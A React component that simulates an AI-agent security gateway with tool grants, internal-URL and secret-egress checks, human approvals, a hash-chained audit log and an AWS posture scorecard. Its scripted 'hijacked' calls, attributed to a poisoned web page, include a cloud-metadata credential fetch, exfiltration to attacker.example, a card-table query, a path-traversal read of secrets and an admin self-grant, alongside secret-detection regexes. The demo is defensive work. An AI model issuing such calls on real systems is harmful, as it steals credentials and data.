'use client';
// AgentTrust-Gateway, played in the browser: the gateway's policy checks, human approvals,
// the hash-chained audit log and the AWS posture scanner. Ported from
// github.com/S18-01/AgentTrust-Gateway (agenttrust/policy.py, audit.py, posture.py).
// Everything is simulated locally; nothing leaves the page.
import { useEffect, useMemo, useRef, useState } from 'react';

const REPO = 'https://github.com/S18-01/AgentTrust-Gateway';

type Rule = { deny?: boolean; approval?: boolean; domains?: string[]; buckets?: string[]; denyPrefixes?: string[]; paths?: string[]; readOnly?: boolean; denyTables?: string[]; maxRows?: number; external?: boolean };
const POLICY: Record<string, Record<string, Rule>> = {
  'support-bot': { 'kb.search': {}, 'http.get': { domains: ['docs.nimbus.example', 'status.nimbus.example'] }, 'ticket.create': {}, 'email.send': { external: true, approval: true } },
  'finops-agent': { 's3.get_object': { buckets: ['nimbus-reports'], denyPrefixes: ['secrets/', 'pii/'] }, 'sql.query': { readOnly: true, maxRows: 1000, denyTables: ['users_pii', 'payment_cards'] }, 'slack.post': { external: true } },
  'ops-agent': { 'ec2.describe_instances': {}, 'cloudwatch.get_metrics': {}, 'ec2.stop_instances': { approval: true }, 'ec2.terminate_instances': { deny: true }, 'iam.get_role': {}, 'iam.*': { deny: true }, 'fs.read': { paths: ['/var/log/app', '/etc/app/config'] }, 'shell.exec': { deny: true } },
};

const CONTROLS = [
  ['grants', 'Tool grants', 'Only tools granted to the agent run'],
  ['network', 'Internal URL block', 'No metadata service, private IPs or localhost'],
  ['domains', 'Domain allowlist', 'Web tools reach approved sites only'],
  ['egress', 'Secret egress check', 'Secrets and personal data cannot leave'],
  ['data', 'Data scope', 'Buckets, paths, tables and read-only SQL'],
  ['approval', 'Human approval', 'Risky actions wait for a person'],
] as const;
type Ctl = typeof CONTROLS[number][0];

type Call = { agent: string; tool: string; args: Record<string, unknown>; hijack?: boolean; story: string };
const DAY: Call[] = [
  { agent: 'support-bot', tool: 'kb.search', args: { query: 'export notes to PDF' }, story: 'Customer asks how to export' },
  { agent: 'support-bot', tool: 'http.get', args: { url: 'https://status.nimbus.example/api/incidents' }, story: 'Checks the status page' },
  { agent: 'support-bot', tool: 'http.get', args: { url: 'http://169.254.169.254/latest/meta-data/iam/security-credentials/' }, hijack: true, story: 'A poisoned web page told it to grab cloud keys' },
  { agent: 'support-bot', tool: 'http.get', args: { url: 'https://collect.attacker.example/?d=notes' }, hijack: true, story: 'Tries to send data to an outside site' },
  { agent: 'finops-agent', tool: 'sql.query', args: { query: 'SELECT service, SUM(cost) FROM billing_daily GROUP BY service LIMIT 50' }, story: 'Monthly cost rollup' },
  { agent: 'finops-agent', tool: 'sql.query', args: { query: 'SELECT email, card_last4 FROM payment_cards LIMIT 10' }, hijack: true, story: 'Reaches for the card table' },
  { agent: 'finops-agent', tool: 'slack.post', args: { channel: '#finops', text: 'Nov spend $41,200 (-6%). Top: EC2 $18.1k' }, story: 'Posts the summary' },
  { agent: 'finops-agent', tool: 'slack.post', args: { channel: '#general', text: 'creds AKIAIOSFODNN7EXAMPLE' }, hijack: true, story: 'Leaks an AWS key into Slack' },
  { agent: 'finops-agent', tool: 's3.get_object', args: { bucket: 'nimbus-reports', key: 'cost/../secrets/db.env' }, hijack: true, story: 'Path trick to read secrets' },
  { agent: 'ops-agent', tool: 'ec2.stop_instances', args: { instance_ids: ['i-0abc123def'] }, story: 'Proposes stopping a hot instance' },
  { agent: 'ops-agent', tool: 'iam.attach_role_policy', args: { role: 'ops-agent-role', policy: 'AdministratorAccess' }, hijack: true, story: 'Tries to make itself admin' },
  { agent: 'ops-agent', tool: 'fs.read', args: { path: '/var/log/app/sync-api.log' }, story: 'Reads the app log' },
];

const SECRETS: [string, RegExp][] = [['AWS key', /\b(AKIA|ASIA)[A-Z0-9]{16}\b/], ['private key', /-----BEGIN [A-Z ]*PRIVATE KEY-----/], ['token', /\bgh[pousr]_[A-Za-z0-9]{36,}\b/], ['password', /\b(password|secret|api[_-]?key)\s*[:=]\s*\S{6,}/i], ['SSN', /\b\d{3}-\d{2}-\d{4}\b/]];
const SQL_WRITE = /\b(insert|update|delete|drop|alter|truncate|create|grant|revoke|merge|replace)\b/i;

function hostIp(host: string): string {
  const h = host.replace(/^\[|\]$/g, '').toLowerCase();
  const nip = h.match(/(\d{1,3}(?:\.\d{1,3}){3})\.(nip|sslip|xip)\.io$/);
  if (nip) return nip[1];
  if (/^\d{1,3}(\.\d{1,3}){3}$/.test(h)) return h;
  const v6 = h.match(/^::ffff:(\d+\.\d+\.\d+\.\d+)$/);
  if (v6) return v6[1];
  return '';
}
function internalReason(raw: string): string | null {
  let u: URL;
  try { u = new URL(raw); } catch { return 'URL could not be parsed'; }
  if (u.protocol !== 'http:' && u.protocol !== 'https:') return `scheme '${u.protocol.replace(':', '')}' is not allowed`;
  const typed = raw.match(/^[a-z]+:\/\/([^/?#:]+|\[[^\]]+\])/i)?.[1] ?? u.hostname;
  const host = u.hostname.toLowerCase();
  if (host === 'localhost' || host.endsWith('.internal') || host === 'metadata') return `${host} is an internal name`;
  const ip = hostIp(host);
  if (ip) {
    if (ip === '169.254.169.254') return `${typed} is the cloud metadata endpoint`;
    const p = ip.split('.').map(Number);
    if (p[0] === 10 || p[0] === 127 || p[0] === 0 || (p[0] === 172 && p[1] >= 16 && p[1] <= 31) || (p[0] === 192 && p[1] === 168) || (p[0] === 169 && p[1] === 254)) return `${typed} is an internal address`;
  }
  return null;
}

type Dec = { action: 'allow' | 'deny' | 'require_approval'; rule: string; reason: string; owasp?: string };
function evaluate(c: Call, on: Record<Ctl, boolean>): Dec {
  const grants = POLICY[c.agent];
  if (!grants) return { action: 'deny', rule: 'unknown_agent', reason: `${c.agent} is not registered`, owasp: 'LLM06' };
  let rule: Rule | undefined = grants[c.tool];
  if (!rule) {
    const g = Object.keys(grants).filter(k => k.endsWith('*') && c.tool.startsWith(k.slice(0, -1)));
    rule = g.length ? grants[g[0]] : undefined;
  }
  if (on.grants) {
    if (!rule) return { action: 'deny', rule: 'tool_not_granted', reason: `'${c.tool}' is not granted to ${c.agent}`, owasp: 'LLM06' };
    if (rule.deny) return { action: 'deny', rule: 'tool_denied', reason: `'${c.tool}' is explicitly denied for ${c.agent}`, owasp: 'LLM06' };
  }
  const r = rule ?? {};
  for (const [k, v] of Object.entries(c.args)) {
    if (typeof v !== 'string' || !/^[a-z][a-z0-9+.-]*:\/\//i.test(v)) continue;
    const why = internalReason(v);
    if (why && on.network) return { action: 'deny', rule: 'internal_url', reason: `'${k}' points inside the network: ${why}`, owasp: 'LLM06' };
    const host = (() => { try { return new URL(v).hostname; } catch { return ''; } })();
    if (on.domains && r.domains && !r.domains.some(d => host === d || host.endsWith('.' + d))) return { action: 'deny', rule: 'domain_not_allowed', reason: `${host} is not an approved site`, owasp: 'LLM06' };
  }
  if (on.egress && r.external) {
    const text = JSON.stringify(c.args);
    const hit = SECRETS.find(([, rx]) => rx.test(text));
    if (hit) return { action: 'deny', rule: 'sensitive_egress', reason: `arguments carry a ${hit[0]} to an outside destination`, owasp: 'LLM02' };
  }
  if (on.data) {
    const { bucket, key, path, query } = c.args as Record<string, string>;
    if (r.buckets && bucket && !r.buckets.includes(bucket)) return { action: 'deny', rule: 'bucket_not_allowed', reason: `bucket '${bucket}' is out of scope`, owasp: 'LLM06' };
    if (key && key.split('/').includes('..')) return { action: 'deny', rule: 'path_traversal', reason: `'${key}' tries to leave its folder`, owasp: 'LLM06' };
    if (key && r.denyPrefixes?.some(p => key.startsWith(p))) return { action: 'deny', rule: 'prefix_denied', reason: `'${key}' is protected`, owasp: 'LLM02' };
    if (path && r.paths && !r.paths.some(p => path === p || path.startsWith(p + '/')) ) return { action: 'deny', rule: 'path_not_allowed', reason: `'${path}' is outside the allowed folders`, owasp: 'LLM06' };
    if (path && path.split('/').includes('..')) return { action: 'deny', rule: 'path_not_allowed', reason: `'${path}' tries to leave its folder`, owasp: 'LLM06' };
    if (query) {
      if (r.readOnly && SQL_WRITE.test(query)) return { action: 'deny', rule: 'sql_write', reason: 'this agent has read-only database access', owasp: 'LLM06' };
      const t = r.denyTables?.find(t => new RegExp(`\\b${t}\\b`, 'i').test(query));
      if (t) return { action: 'deny', rule: 'table_denied', reason: `table '${t}' holds protected data`, owasp: 'LLM02' };
      const lim = query.match(/\blimit\s+(\d+)/i);
      if (r.maxRows && (!lim || +lim[1] > r.maxRows)) return { action: 'deny', rule: 'row_limit', reason: `queries need LIMIT ≤ ${r.maxRows}`, owasp: 'LLM10' };
    }
  }
  if (on.approval && r.approval) return { action: 'require_approval', rule: 'human_approval', reason: `'${c.tool}' changes real things, so a person must approve it` };
  return { action: 'allow', rule: 'policy_match', reason: on.grants ? 'granted, and every argument passes' : 'no tool grants checked, so it runs' };
}

// ---------- audit chain (SHA-256, like agenttrust/audit.py) ----------
async function sha256(text: string) {
  const buf = await crypto.subtle.digest('SHA-256', new TextEncoder().encode(text));
  return [...new Uint8Array(buf)].map(b => b.toString(16).padStart(2, '0')).join('');
}
type Rec = { i: number; call: Call; d: Dec; status?: 'approved' | 'rejected'; body: string; prev: string; hash: string };

// ---------- posture (agenttrust/posture.py, synthetic account) ----------
type Fnd = { id: string; sev: 'critical' | 'high' | 'medium' | 'low'; t: string; fix: string };
const W = { critical: 40, high: 20, medium: 10, low: 4 };
const WORKLOADS: { name: string; kind: string; f: Fnd[] }[] = [
  { name: 'support-bot', kind: 'Lambda', f: [] },
  { name: 'finops-agent', kind: 'Lambda', f: [{ id: 'K-IAM-003', sev: 'medium', t: 's3:* on every bucket', fix: 'Scope to nimbus-reports, read-only' }, { id: 'K-AI-001', sev: 'medium', t: 'No guardrail on model calls', fix: 'Attach a guardrail' }] },
  { name: 'ops-agent', kind: 'EC2', f: [{ id: 'K-IAM-002', sev: 'high', t: 'Role can escalate itself (iam:PassRole)', fix: 'Remove iam:PassRole, iam:AttachRolePolicy' }, { id: 'K-EC2-001', sev: 'high', t: 'IMDSv1 allowed', fix: 'Require IMDSv2, hop limit 1' }, { id: 'K-LOG-001', sev: 'medium', t: 'Model logging off', fix: 'Turn on invocation logging' }, { id: 'K-AI-002', sev: 'low', t: 'Model version not pinned', fix: 'Pin the model version' }] },
  { name: 'labs-notebook-agent', kind: 'Lambda', f: [{ id: 'K-IAM-001', sev: 'critical', t: 'Role is a full administrator', fix: 'Least-privilege policy' }, { id: 'K-NET-001', sev: 'high', t: 'Public URL, no sign-in', fix: 'Require IAM auth' }, { id: 'K-SEC-001', sev: 'high', t: 'AWS key in env vars', fix: 'Move to Secrets Manager' }, { id: 'K-AI-001', sev: 'medium', t: 'No guardrail', fix: 'Attach a guardrail' }, { id: 'K-LOG-001', sev: 'medium', t: 'Model logging off', fix: 'Turn on logging' }, { id: 'K-GOV-001', sev: 'medium', t: 'Not governed by AgentTrust-Gateway', fix: 'Register in policy' }] },
];
const scoreOf = (f: Fnd[]) => Math.max(0, 100 - f.reduce((s, x) => s + W[x.sev], 0));
const gradeOf = (s: number) => (s >= 90 ? 'A' : s >= 75 ? 'B' : s >= 60 ? 'C' : s >= 40 ? 'D' : 'F');

function Gateway() {
  const [on, setOn] = useState<Record<Ctl, boolean>>({ grants: true, network: true, domains: true, egress: true, data: true, approval: true });
  const [recs, setRecs] = useState<Rec[]>([]);
  const [step, setStep] = useState(-1);
  const [tampered, setTampered] = useState<number | null>(null);
  const [chain, setChain] = useState<{ ok: boolean; at?: number } | null>(null);
  const prevRef = useRef('0'.repeat(64));
  const running = step >= 0 && step < DAY.length;

  useEffect(() => {
    if (!running) return;
    const id = setTimeout(async () => {
      const call = DAY[step];
      const d = evaluate(call, on);
      const body = JSON.stringify({ agent: call.agent, tool: call.tool, action: d.action, rule: d.rule });
      const prev = prevRef.current;
      const hash = await sha256(prev + body);
      prevRef.current = hash;
      setRecs(r => [...r, { i: step, call, d, body, prev, hash }]);
      setStep(s => s + 1);
    }, step === 0 ? 200 : 520);
    return () => clearTimeout(id);
  }, [step, running, on]);

  const start = () => { prevRef.current = '0'.repeat(64); setRecs([]); setTampered(null); setChain(null); setStep(0); };
  const decide = (i: number, ok: boolean) => setRecs(r => r.map(x => (x.i === i ? { ...x, status: ok ? 'approved' : 'rejected' } : x)));

  const verify = async (list: Rec[]) => {
    let prev = '0'.repeat(64);
    for (let k = 0; k < list.length; k++) {
      const h = await sha256(prev + list[k].body);
      if (h !== list[k].hash || list[k].prev !== prev) return setChain({ ok: false, at: k + 1 });
      prev = list[k].hash;
    }
    setChain({ ok: true });
  };
  const tamper = () => {
    const k = recs.findIndex(r => r.d.action === 'deny');
    if (k < 0) return;
    const next = recs.map((r, j) => (j === k ? { ...r, body: r.body.replace('"deny"', '"allow"') } : r));
    setRecs(next); setTampered(k); verify(next);
  };

  const done = step >= DAY.length;
  const risky = recs.filter(r => r.call.hijack);
  const stopped = risky.filter(r => r.d.action !== 'allow').length;
  const normalBlocked = recs.filter(r => !r.call.hijack && r.d.action === 'deny').length;
  const offCount = Object.values(on).filter(v => !v).length;

  return (
    <>
      <div className="ks-ctl">
        <div className="bl-h"><span>Policy controls</span><small>turn one off and run again</small></div>
        <div className="ks-tg">
          {CONTROLS.map(([k, n, d]) => (
            <button key={k} className={on[k] ? 'on' : ''} aria-pressed={on[k]} title={d} onClick={() => { setOn(o => ({ ...o, [k]: !o[k] })); setStep(-1); }}>
              <i />{n}
            </button>
          ))}
        </div>
        <button className="bl-run ks-run" onClick={running ? undefined : start} disabled={running}>{running ? 'Agents working…' : done ? 'Run the day again' : 'Run a day of agent activity'} <span aria-hidden>▸</span></button>
      </div>

      {recs.length > 0 && (
        <ol className="ks-feed" aria-live="polite">
          {recs.map((r, k) => {
            const act = r.status ?? r.d.action;
            return (
              <li key={r.i} className={'ks-row ' + act + (r.call.hijack ? ' hj' : '') + (tampered === k ? ' tam' : '')}>
                <span className="who">{r.call.agent}</span>
                <code>{r.call.tool}</code>
                <span className="story">{r.call.hijack && <b className="hjt">hijacked</b>}{r.call.story}</span>
                <span className="pill">{act === 'require_approval' ? 'needs approval' : act}</span>
                <span className="why">{r.d.reason}{r.d.owasp && <em>{r.d.owasp}</em>}</span>
                {r.d.action === 'require_approval' && !r.status && (
                  <span className="ks-ap"><button onClick={() => decide(r.i, true)}>Approve as Priya</button><button onClick={() => decide(r.i, false)}>Reject</button></span>
                )}
                <span className="hash">#{r.hash.slice(0, 10)}</span>
              </li>
            );
          })}
        </ol>
      )}

      {done && (
        <>
          <div className={'bl-verdict ' + (stopped === risky.length && !normalBlocked ? 'good' : 'bad')}>
            <b>{stopped}/{risky.length} hijacked calls stopped · {normalBlocked} normal calls blocked</b>
            <span>{offCount === 0 ? 'Every control is on. Try turning off the egress check or internal URL block and run again to see what slips through.' : stopped < risky.length ? `With ${offCount} control${offCount > 1 ? 's' : ''} off, ${risky.length - stopped} hijacked call${risky.length - stopped > 1 ? 's' : ''} got through. That is why each one exists.` : 'Still safe: another control caught what the disabled one would have.'}</span>
          </div>
          <div className="ks-audit">
            <div className="bl-h"><span>Audit log · SHA-256 hash chain</span><small>{recs.length} records</small></div>
            <p>Each record stores the hash of the one before it, so nobody can quietly edit history. Try hiding a block:</p>
            <div className="ks-ab">
              <button onClick={() => verify(recs)}>Verify chain</button>
              <button className="warn" onClick={tamper} disabled={tampered !== null}>Edit a past “deny” to “allow”</button>
              {chain && <span className={chain.ok ? 'ok' : 'bad'}>{chain.ok ? `✓ ${recs.length} records, chain intact` : `✗ Tampering detected at record ${chain.at}`}</span>}
            </div>
          </div>
        </>
      )}
    </>
  );
}

function Posture() {
  const [fixed, setFixed] = useState<Set<string>>(new Set());
  const rows = useMemo(() => WORKLOADS.map(w => {
    const open = w.f.filter(f => !fixed.has(w.name + f.id));
    const s = scoreOf(open);
    return { ...w, open, s, g: gradeOf(s) };
  }), [fixed]);
  const avg = Math.round(rows.reduce((a, r) => a + r.s, 0) / rows.length);
  return (
    <>
      <div className="ks-sum"><b>{avg}</b><span>/100 average · account 123456789012 · 4 agent workloads</span>{fixed.size > 0 && <button onClick={() => setFixed(new Set())}>Reset</button>}</div>
      <div className="ks-wl">
        {rows.map(w => (
          <div key={w.name} className={'ks-card g' + w.g}>
            <div className="ks-ring" style={{ ['--p' as string]: w.s }}><b>{w.g}</b><small>{w.s}</small></div>
            <div className="ks-wn"><b>{w.name}</b><small>{w.kind}</small></div>
            {w.open.length === 0 ? <p className="ks-clean">No findings ✓</p> : (
              <ul>
                {w.open.map(f => (
                  <li key={f.id}>
                    <span className={'sev ' + f.sev}>{f.sev}</span>
                    <span className="t">{f.t}</span>
                    <button onClick={() => setFixed(s => new Set(s).add(w.name + f.id))} title={f.fix}>Fix</button>
                  </li>
                ))}
              </ul>
            )}
          </div>
        ))}
      </div>
    </>
  );
}

export function KestrelLab() {
  const [tab, setTab] = useState<'gw' | 'ps'>('gw');
  return (
    <div className="gl bl ks">
      <p className="lab-lead">This is <b>AgentTrust-Gateway</b>, my security control plane for AI agents, running in your browser. Three agents work a normal day, and some of their calls come from agents that were tricked. <b>Watch the gateway allow, block or hold each tool call</b>, approve a risky one yourself, then try to tamper with the audit log. Nothing leaves this page.</p>
      <div className="bl-mode" role="tablist">
        <button role="tab" aria-selected={tab === 'gw'} className={tab === 'gw' ? 'on good' : ''} onClick={() => setTab('gw')}><i />Gateway · tool calls</button>
        <button role="tab" aria-selected={tab === 'ps'} className={tab === 'ps' ? 'on good' : ''} onClick={() => setTab('ps')}><i />Posture · AWS agents</button>
      </div>
      {tab === 'gw' ? <Gateway /> : <Posture />}
      <p className="gl-note">The real AgentTrust-Gateway runs this policy engine as an HTTP gateway, scans live AWS through a read-only OIDC role, and fails pull requests that ship unsafe agent configs. 75 tests; 34/34 risky calls blocked with 0/16 normal calls wrongly blocked on its assessment suite. <a href={REPO} target="_blank" rel="noreferrer">See the code ↗</a></p>
    </div>
  );
}
